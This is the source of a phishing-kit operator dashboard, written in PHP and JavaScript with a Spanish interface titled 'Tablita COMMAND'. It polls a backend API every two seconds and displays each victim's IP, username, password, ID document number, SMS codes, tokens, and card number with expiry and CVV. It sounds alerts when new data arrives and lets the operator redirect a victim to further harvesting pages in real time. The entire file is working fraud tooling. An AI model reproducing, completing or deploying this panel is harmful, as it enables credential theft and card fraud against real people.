<?php require 'config.php'; checkLogin(); ?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>Tablita CENTER</title>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <style>
        :root { --bg: #080808; --card: #121212; --accent: #9c150b; --border: #222; --green: #00ff88; --gold: #f1c40f; }
        body { background: var(--bg); color: #fff; font-family: 'Inter', sans-serif; margin: 0; padding: 20px; }
        .top-bar { display: flex; justify-content: space-between; align-items: center; padding: 15px 25px; background: #000; border: 1px solid var(--border); border-radius: 10px; margin-bottom: 20px; }
        .btn-tool { background: #1a1a1a; border: 1px solid #333; color: white; padding: 8px 15px; cursor: pointer; border-radius: 5px; text-decoration: none; font-size: 13px; }
        .row-card { 
            background: var(--card); border: 1px solid var(--border); border-radius: 12px; 
            display: grid; grid-template-columns: 0.6fr 1fr 1fr 1.8fr 1.2fr 1fr 1fr; 
            align-items: center; padding: 15px; margin-bottom: 10px; transition: 0.3s;
        }
        .label { display: block; color: #555; font-size: 10px; text-transform: uppercase; margin-bottom: 4px; }
        .val { font-weight: bold; font-size: 13px; font-family: monospace; }
        .actions { display: flex; gap: 8px; justify-content: flex-end; }
        .btn-act { width: 35px; height: 35px; border-radius: 6px; border: none; color: white; cursor: pointer; display: flex; align-items: center; justify-content: center; font-size: 16px; }
        #notif-history { position: fixed; bottom: 20px; left: 20px; background: #111; border: 1px solid var(--border); width: 280px; max-height: 250px; overflow-y: auto; border-radius: 8px; padding: 10px; z-index: 100; }
        .hist-item { border-bottom: 1px solid #222; padding: 8px 0; color: #aaa; font-size: 11px; display: flex; justify-content: space-between; align-items: center; }
        #modal-redir { display: none; position: fixed; top: 50%; left: 50%; transform: translate(-50%, -50%); background: #1a1a1a; border: 2px solid var(--accent); padding: 30px; z-index: 1000; border-radius: 15px; width: 350px; }
        .modal-overlay { display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.8); z-index: 999; }
    </style>
</head>
<body>

<audio id="snd" src="https://assets.mixkit.co/active_storage/sfx/2869/2869-preview.mp3"></audio>
<div class="modal-overlay" id="overlay" onclick="closeModal()"></div>

<div class="top-bar">
    <div>Tablita <span style="color:var(--accent)">COMMAND</span></div>
    <div>
        <button id="btn-sound" class="btn-tool" onclick="toggleSound()"><i class="fa-solid fa-volume-high"></i></button>
        <a href="perfil.php" class="btn-tool"><i class="fa-solid fa-user-gear"></i> GESTIÓN</a>
        <a href="logout.php" class="btn-tool" style="background:var(--accent); border:none;"><i class="fa-solid fa-power-off"></i></a>
    </div>
</div>

<div id="display-entries"></div>

<div id="modal-redir">
    <h3>Redirigir Usuario</h3>
    <input type="text" id="target-page" style="width:100%; padding:10px; background:#000; border:1px solid #333; color:white; border-radius:5px;">
    <div style="margin-top:15px; font-size:12px; color:#888;">
        Comandos: <span style="color:var(--accent); cursor:pointer;" onclick="setCmd('sms')">sms</span> | <span style="color:var(--accent); cursor:pointer;" onclick="setCmd('token')">token</span> | <span style="color:var(--accent); cursor:pointer;" onclick="setCmd('tarjeta')">tarjeta</span>
    </div>
    <button onclick="executeRedir()" style="width:100%; margin-top:20px; padding:12px; background:var(--accent); border:none; color:white; font-weight:bold; cursor:pointer;">EJECUTAR</button>
</div>

<div id="notif-history">
    <div style="display:flex; justify-content:space-between; font-size:11px; font-weight:bold; padding-bottom:5px; border-bottom:1px solid #333;">
        LOGS <button style="background:none; border:none; color:#555; cursor:pointer;" onclick="clearHist()">LIMPIAR</button>
    </div>
    <div id="hist-content"></div>
</div>

<script>
    // Variables globales
    let soundEnabled = false; // Siempre desactivado al inicio
    let currentIp = null;
    let lastState = {};
    let userInteracted = false;

    // Detectar interacción del usuario (para autoplay)
    window.addEventListener('click', () => { 
        userInteracted = true; 
    }, { once: true });

    function toggleSound() {
        soundEnabled = !soundEnabled;
        const btn = document.getElementById('btn-sound');
        if (soundEnabled) {
            btn.innerHTML = '<i class="fa-solid fa-volume-high"></i>';
            addLog("Sonido activado");
        } else {
            btn.innerHTML = '<i class="fa-solid fa-volume-xmark"></i>';
            addLog("Sonido desactivado");
        }
    }

    function fetchEntries() {
        fetch('api.php?action=get').then(res => res.json()).then(data => {
            const container = document.getElementById('display-entries');
            container.innerHTML = '';
            
            data.forEach(e => {
                let playSnd = false;
                let notificationMessage = '';

                // 1. Detectar NUEVA ENTRADA (IP Nueva)
                if (!lastState[e.ip]) {
                    playSnd = true;
                    notificationMessage = "NUEVA ENTRADA: " + e.ip;
                    addLog(notificationMessage);
                } 
                // Solo verificar las otras notificaciones si ya existe la IP
                else {
                    // 2. Detectar SMS nuevo
                    if (lastState[e.ip].sms !== e.sms && e.sms) { 
                        playSnd = true; 
                        notificationMessage = "SMS RECIBIDO: " + e.ip;
                        addLog(notificationMessage);
                    }
                    
                    // 3. Detectar Token nuevo
                    if (lastState[e.ip].token !== e.token && e.token) { 
                        playSnd = true; 
                        notificationMessage = "TOKEN RECIBIDO: " + e.ip;
                        addLog(notificationMessage);
                    }
                    
                    // 4. Detectar Tarjeta nueva
                    if (lastState[e.ip].card !== e.card && e.card) { 
                        playSnd = true; 
                        notificationMessage = "TARJETA RECIBIDA: " + e.ip;
                        addLog(notificationMessage);
                    }
                }

                // Guardar solo los campos que necesitamos para comparar
                lastState[e.ip] = {
                    sms: e.sms || '',
                    token: e.token || '',
                    card: e.card || '',
                };

                // Ejecutar sonido si hay notificación y el usuario interactuó
                if (playSnd && soundEnabled && userInteracted) {
                    try {
                        const audio = document.getElementById('snd');
                        audio.currentTime = 0;
                        audio.play().catch(() => {});
                    } catch (err) {
                        console.error("Error con audio:", err);
                    }
                }

                // Mostrar la entrada en la tabla
                container.innerHTML += `
                    <div class="row-card" style="border: 2px solid ${e.marcado_por || '#222'}; box-shadow: ${e.marcado_por ? 'inset 0 0 10px '+e.marcado_por : 'none'}">
                        <div class="col"><span style="color:var(--green); font-size:10px;">● ${e.status.toUpperCase()}</span></div>
                        <div class="col"><span class="label">IP</span><span class="val">${e.ip}</span></div>
                        <div class="col"><span class="label">Ubicación</span><span class="val" style="color:var(--accent)">${e.pagina}</span></div>
                        <div class="col">
                            <span class="label">Acceso</span>
                            <span class="val"><span style="color:#555">U:</span> ${e.usuario}</span><br>
                            <span class="val"><span style="color:#555">P:</span> ${e.clave}</span>
                        </div>
                        <div class="col">
                            <span class="label">Documento</span>
                            <span class="val"><span style="color:#555">${e.tipo_doc}:</span> ${e.documento}</span>
                        </div>
                        <div class="col">
                            <span class="label">Datos Capturados</span>
                            <div style="font-size:12px; line-height:1.5;">
                                ${e.sms ? `<div style="color:var(--gold)"><b>SMS:</b> ${e.sms}</div>` : ''}
                                ${e.token ? `<div style="color:var(--green)"><b>TOKEN:</b> ${e.token}</div>` : ''}
                                ${e.card ? `
                                    <div style="color:#38bdf8; border-top:1px solid #222; margin-top:5px; padding-top:5px;">
                                        <b>TARJETA:</b> ${e.card}<br>
                                        <b>EXP:</b> ${e.fecha_v} | <b>CVV:</b> ${e.cvv}
                                    </div>` : ''}
                                ${(!e.sms && !e.token && !e.card) ? '<small style="color:#222">Esperando datos...</small>' : ''}
                            </div>
                        </div>
                        <div class="actions">
                            <button class="btn-act" style="background:var(--accent)" onclick="openRedir('${e.ip}')" title="Redirigir"><i class="fa-solid fa-paper-plane"></i></button>
                            <button class="btn-act" style="background:var(--gold); color:#000" onclick="act('block', '${e.ip}')" title="Bloquear"><i class="fa-solid fa-user-slash"></i></button>
                            <button class="btn-act" style="background:#333" onclick="act('mark', '${e.ip}')" title="Marcar/Desmarcar"><i class="fa-solid fa-highlighter"></i></button>
                            <button class="btn-act" style="background:#444" onclick="act('delete', '${e.ip}')" title="Borrar"><i class="fa-solid fa-trash"></i></button>
                        </div>
                    </div>
                `;
            });
        }).catch(err => console.error("Error fetching entries:", err));
    }

    function act(t, ip) { fetch(`api.php?action=${t}&ip=${ip}`).then(() => fetchEntries()); }
    function openRedir(ip) { 
        currentIp = ip; 
        document.getElementById('overlay').style.display='block'; 
        document.getElementById('modal-redir').style.display='block'; 
    }
    
    function closeModal() { 
        document.getElementById('overlay').style.display='none'; 
        document.getElementById('modal-redir').style.display='none'; 
    }
    
    function setCmd(c) { 
        document.getElementById('target-page').value = c; 
    }
    
    function executeRedir() {
        let p = document.getElementById('target-page').value;
        if(!p.includes('.php')) p += '.php';
        fetch(`api.php?action=set_redirect&ip=${currentIp}&to=${p}`)
            .then(() => { 
                addLog(`REDIRECCION: ${currentIp} -> ${p}`); 
                closeModal(); 
                fetchEntries(); 
            });
    }
    
    function addLog(m) {
        const h = document.getElementById('hist-content');
        const d = document.createElement('div'); 
        d.className = 'hist-item';
        
        const now = new Date();
        const timeStr = now.getHours().toString().padStart(2, '0') + ':' + 
                       now.getMinutes().toString().padStart(2, '0') + ':' + 
                       now.getSeconds().toString().padStart(2, '0');
        
        d.innerHTML = `
            <div style="font-size:9px; color:#666;">${timeStr}</div>
            <div>${m}</div>
            <button style="background:none; border:none; color:#555; cursor:pointer;" onclick="this.parentElement.parentElement.remove()">×</button>
        `;
        
        h.prepend(d);
        
        // Limitar historial a 50 items
        const items = h.querySelectorAll('.hist-item');
        if (items.length > 50) {
            items[items.length - 1].remove();
        }
    }
    
    function clearHist() { 
        document.getElementById('hist-content').innerHTML = ''; 
        addLog("Historial limpiado");
    }

    // Inicializar
    document.addEventListener('DOMContentLoaded', function() {
        // Configurar botón de sonido inicial (desactivado)
        document.getElementById('btn-sound').innerHTML = '<i class="fa-solid fa-volume-xmark"></i>';
        addLog("Sistema iniciado. Sonido desactivado por defecto.");
        
        // Iniciar polling
        fetchEntries();
        setInterval(fetchEntries, 2000);
    });
</script>
</body>
</html>